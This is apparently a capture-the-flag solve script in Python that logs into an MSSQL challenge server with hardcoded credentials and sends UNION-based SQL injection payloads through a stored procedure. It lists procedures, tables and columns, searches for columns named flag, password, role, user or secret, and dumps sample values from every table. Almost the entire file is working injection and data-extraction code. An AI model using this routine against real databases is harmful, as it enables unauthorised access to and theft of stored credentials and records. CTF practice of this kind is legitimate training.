#!/usr/bin/env python3
import pymssql

HOST = "challenges.ringzer0ctf.com"
PORT = 10360
USER = "worker"
PASSWORD = "NorthSec2023!"
DB = "god"


def connect():
    return pymssql.connect(server=HOST, port=PORT, user=USER, password=PASSWORD, database=DB, login_timeout=8, timeout=20)


def exec_payload(cur, select_tail):
    payload = "' UNION SELECT 0," + select_tail + "--"
    try:
        cur.execute("EXEC [dbo].[UnionSQLi] @username=%s, @password=%s", (payload, "x"))
        rows = []
        while True:
            if cur.description:
                rows += [tuple(r) for r in cur.fetchall()]
            if not cur.nextset():
                break
        return rows
    except Exception as e:
        return [("ERROR", str(e), "")]


def show(cur, label, tail):
    print(f"\n=== {label} ===")
    print("TAIL:", tail)
    rows = exec_payload(cur, tail)
    for row in rows:
        print("ROW:", row)
    return rows


def main():
    conn = connect()
    cur = conn.cursor()
    show(cur, "db-user-version", "DB_NAME(), SYSTEM_USER")
    show(cur, "procedures", "name, type_desc FROM sys.objects WHERE type IN ('P','FN','IF','TF')")
    show(cur, "tables", "name, type_desc FROM sys.objects WHERE type='U'")
    show(cur, "all-columns", "OBJECT_NAME(object_id), name FROM sys.columns")
    show(cur, "interesting-columns", "OBJECT_NAME(object_id), name FROM sys.columns WHERE name LIKE '%flag%' OR name LIKE '%pass%' OR name LIKE '%role%' OR name LIKE '%user%' OR name LIKE '%secret%'")

    table_rows = show(cur, "table-column-pairs", "t.name, c.name FROM sys.tables t JOIN sys.columns c ON t.object_id=c.object_id")
    tables = sorted({r[1] for r in table_rows if len(r) == 3 and r[0] != "ERROR"})
    for t in tables:
        col_rows = exec_payload(cur, f"'{t}', c.name FROM sys.columns c JOIN sys.tables t ON c.object_id=t.object_id WHERE t.name='{t}'")
        cols = [r[2] for r in col_rows if len(r) == 3 and r[0] != "ERROR"]
        print(f"\n=== sample {t} ({', '.join(cols)}) ===")
        for col in cols[:8]:
            # Cast every column to varchar so we can see values in the string slots.
            tail = f"'{t}.{col}', CAST([{col}] AS varchar(4000)) FROM [{t}]"
            rows = exec_payload(cur, tail)
            print(f"-- {col}")
            for row in rows[:20]:
                print("ROW:", row)


if __name__ == "__main__":
    main()
